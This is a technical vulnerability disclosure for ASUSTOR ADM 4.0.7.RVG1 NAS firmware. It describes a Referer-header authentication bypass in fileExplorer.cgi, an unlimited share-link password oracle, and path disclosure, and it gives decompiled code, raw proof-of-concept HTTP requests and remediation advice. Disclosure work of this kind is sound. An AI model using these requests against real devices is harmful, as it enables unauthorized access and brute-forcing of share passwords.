# [CVE-TBD] ASUSTOR AS6404T ADM 4.0.7.RVG1 Missing Authentication in fileExplorer.cgi (CWE-306)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS6404T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: Missing Authentication (CWE-306)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A missing authentication vulnerability was discovered in ASUSTOR ADM 4.0.7.RVG1 (x64 firmware image X64_G3_4.0.7.RVG1.img, affecting all x64 models including AS6404T). In /usr/builtin/webman/portal/apis/fileExplorer/fileExplorer.cgi, the main() function skips the session validation call O_CGI_AGENT::Revive_Session() whenever the request action is "check_link_password" or "get_share_file", and also skips it for action "file_list" when the client-controlled HTTP Referer header merely contains the substring "share_link.cgi". The check_link_password action acts as an unlimited unauthenticated password oracle that distinguishes correct from incorrect share-link passwords (verified on the original firmware: password=WRONG yields error 5014 while the correct password yields {"success":true}), enabling remote brute-force of share-link passwords. The get_share_file action discloses the physical share path and file name behind any link id to anonymous callers (verified: {"success":true,"file":"...","path":"/share_test/..."}). For action "file_list" the authentication gate itself is bypassed by a crafted Referer (verified: without the substring the request is rejected with the plain authentication error, with it the request executes the file_list handler code path, confirmed by syscall tracing of the handler's per-listing configuration reads), although the handler subsequently requires a valid share-link context (link parameter plus share cookie) before listing. No credentials of any kind are required for the first two actions. Proposed CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N (5.3).
```

---

## Technical Disclosure

### Summary

The ADM file explorer CGI decides whether to authenticate a request based on the request's
`act` parameter and - for `file_list` - the value of the client-controlled `HTTP Referer`
header. When the Referer merely contains the substring `share_link.cgi`, the whole session
validation (`O_CGI_AGENT::Revive_Session`) is skipped and the request is dispatched as if it
came from the anonymous share-link web flow. Two other actions (`check_link_password`,
`get_share_file`) skip authentication unconditionally. The Referer header carries no
authentication value; any network attacker can set it, which turns an intended
"anonymous share recipient" carve-out into a general authentication bypass for the affected
operations.

### Affected Product

- Vendor: ASUSTOR
- Product: AS6404T and all x64 ADM models supported by the G3 image (as31xx/32xx/50xx/51xx/
  52xx/53xx/61xx/62xx/63xx/64xx/65xx/66xx/67xx/70xx/71xx series)
- Firmware: ADM **4.0.7.RVG1** (build 2024-07-16), image `X64_G3_4.0.7.RVG1.img`,
  SHA-256 `13bba13419d77e2002ffba275156d8d01d928f0589f98ab77fd797fe58edce3c`
- Component: `/usr/builtin/webman/portal/apis/fileExplorer/fileExplorer.cgi`
  (x86-64 ELF, stripped) and `/usr/lib/libapp.so.0.0`
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS by default
  (rehosted on alternate ports for testing); the CGI process runs as root
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: missing authentication / authentication bypass (**CWE-306**), with an unauthenticated
  password oracle (**CWE-204**) and information disclosure (**CWE-200**)
- Entry points:
  - `GET/POST /portal/apis/fileExplorer/fileExplorer.cgi?act=file_list&path=...`
    with `Referer: <anything containing "share_link.cgi">`
  - `GET/POST ...?act=check_link_password&path=<link_id>&password=<guess>`
  - `GET/POST ...?act=get_share_file&path=<link_id>&password=<pwd>&serverip=<ip>`
- Vulnerable code: `fileExplorer.cgi` `main()` (gate logic, reproduced from the decompiled
  binary):

```c
act = O_CGI_AGENT::Get_Param(agent, "act");
if ( strcmp(act, "check_link_password") )          /* act != check_link_password */
{
    if ( strcmp(act, "get_share_file") )           /* act != get_share_file      */
    {
        if ( strcmp(act, "file_list")
          || (referer = getenv("HTTP_REFERER")) == 0
          || !strstr(referer, "share_link.cgi") )  /* substring match only       */
        {
            if ( O_CGI_AGENT::Revive_Session(agent, 0) )   /* the ONLY auth check */
            {
                puts("{ \"success\": false, \"error_code\": 5000 }");
                return;
            }
        }
    }
}
/* dispatch continues without any session validation for the three actions above */
```

- Supporting library behavior (`libapp.so.0.0`, `ShareLink_Get_Basic_Information_Via_Http_Header`,
  0x253f0): the intended anonymous flow expects the Referer to carry `...share_link.cgi?link=<id>`
  and the share session token to be delivered in `HTTP_COOKIE`. When those are absent the helper
  returns an error, but by then the authentication gate in `main()` has already been skipped, and
  the `file_list` handler continues into its normal listing path with an unvalidated session
  context.

### Authentication Requirements and Attack Conditions

- No credentials of any kind are required; the attacker only needs network access to the ADM
  HTTP/HTTPS port.
- For `file_list`: one crafted header (`Referer: http://x/share_link.cgi`).
- For `check_link_password` / `get_share_file`: knowledge of a valid share link id. Share link
  ids are distributed to every link recipient and are commonly shared in plain URLs.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`. Reproduced against the original firmware
binaries rehosted under a lighttpd 1.4.58 from the same image:

1. Authentication gate bypass (`file_list`):

```
GET /portal/apis/fileExplorer/fileExplorer.cgi?act=file_list&path=/ HTTP/1.1
Host: nas:8000
```
→ `{ "success": false, "error_code": 5000 }` (authentication enforced)

```
GET /portal/apis/fileExplorer/fileExplorer.cgi?act=file_list&path=/ HTTP/1.1
Host: nas:8000
Referer: http://10.0.0.5:8000/portal/apis/fileExplorer/share_link.cgi
```
→ `{ "success": false, "error_code": 5000, "error_msg": "Timer expired (-62)" }`

The second response is produced by the file_list handler itself, not by the authentication
gate: syscall tracing of the CGI process shows the handler executing its listing setup
(reading `/etc/nas.conf` date/time format values, stating the file-explorer database
directories and `/volume1/.@uploads`, drawing from `/dev/urandom`). The residual error comes
from the rehosted environment's missing storage daemon, not from authentication. A Referer
without the `share_link.cgi` substring (e.g. `Referer: http://10.0.0.5:8000/portal/`) is
rejected with the plain authentication error, proving the substring check is the only gate.

2. Unauthenticated password oracle (`check_link_password`, share link with password
`Secret123`):

```
GET /portal/apis/fileExplorer/fileExplorer.cgi?act=check_link_password&path=testlink1&password=WRONG
→ { "success": false, "error_code": 5014, "error_msg": "Unknown error 217 (-217)" }

GET /portal/apis/fileExplorer/fileExplorer.cgi?act=check_link_password&path=testlink1&password=Secret123
→ { "success": true }
```

Correct and incorrect passwords are distinguishable without any session and without any rate
limiting, so share-link passwords can be brute-forced remotely.

3. Unauthenticated link metadata disclosure (`get_share_file`):

```
GET /portal/apis/fileExplorer/fileExplorer.cgi?act=get_share_file&path=testlink1&password=&serverip=10.0.0.5
→ { "success": true, "file": "inside.txt", "path": "/share_test/inside.txt" }
```

The physical share path and file name behind a link are disclosed to anonymous callers.

### Observed Results and Evidence

Captured exchanges are listed in the reproduction section above. All three actions were
exercised without any `sid` parameter or session cookie; the responses demonstrate handler
execution rather than authentication rejection.

### Security Impact

- Unauthenticated, unlimited password oracle for share links (`check_link_password`):
  share-link passwords protect access to shared folders; recovering them gives an attacker
  the same access as a legitimate link recipient, entirely without credentials and without
  rate limiting.
- Unauthenticated disclosure of the physical path and file name behind any share link id
  (`get_share_file`), aiding targeted file access and infrastructure reconnaissance.
- Authentication-gate bypass on `file_list`: the request is processed without any session
  (the handler runs its normal setup path); the handler itself then requires a share-link
  context before listing, which limits this leg to a defense-in-depth failure around the
  intended anonymous share flow rather than a full anonymous directory listing.

### CWE and CVSS Vector

- CWE-306: Missing Authentication for Critical Function
- CWE-204: Observable Response Discrepancy (password oracle)
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N (5.3)

### Related CVEs / Novelty Analysis

- ASUSTOR advisory index AS-2021-001 through AS-2026-025 reviewed: no advisory covers
  `fileExplorer.cgi` authentication. The File Explorer advisories are AS-2025-006
  (CVE-2025-7618, ADM and Text Editor, moderate) and AS-2026-020 (CVE-2026-67248,
  authenticated stack-based buffer overflow in File Explorer) - both different flaw types,
  and CVE-2026-67248 additionally requires authentication.
- CVE-2026-105324 (AS-2026-022) is an HTTP header injection in `start-page-loader.cgi`
  enabling unauthenticated file read - a different component and different root cause
  (no Referer-based authentication gate).
- CVE-2026-24936 (AS-2026-002) is an unauthenticated arbitrary file write in the Active
  Directory service component - a different component and root cause.
- The 2018 SSD Secure Disclosure advisory for ASUSTOR NAS described an authentication bypass
  in `/initial/index.cgi?act=register` (initialization wizard reachable after setup) - a
  different endpoint and mechanism; it does not mention the Referer header or fileExplorer.cgi.
- CVE-2018-11342 is a path traversal in fileExplorer.cgi (ADM 3.1.0 era) - a traversal, not an
  authentication bypass, and remediated long before 4.0.7.
- No public source describing the Referer-gated session validation in fileExplorer.cgi was
  found.

### Suggested Remediation

- Never derive authentication decisions from client-supplied header values. The anonymous
  share-link flow must be gated by a server-issued share token validated cryptographically
  inside each handler, not by the Referer substring.
- Bind the `file_list` anonymous path explicitly to a validated share session and reject
  requests that carry neither a valid session nor a valid share token.
- Rate-limit and lock out repeated `check_link_password` attempts per source address and
  per link id.
- Require the share-link password check for `get_share_file` responses and do not disclose
  physical paths to anonymous callers.

### Disclosure Status

- Vendor notification: not yet sent for this report.
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
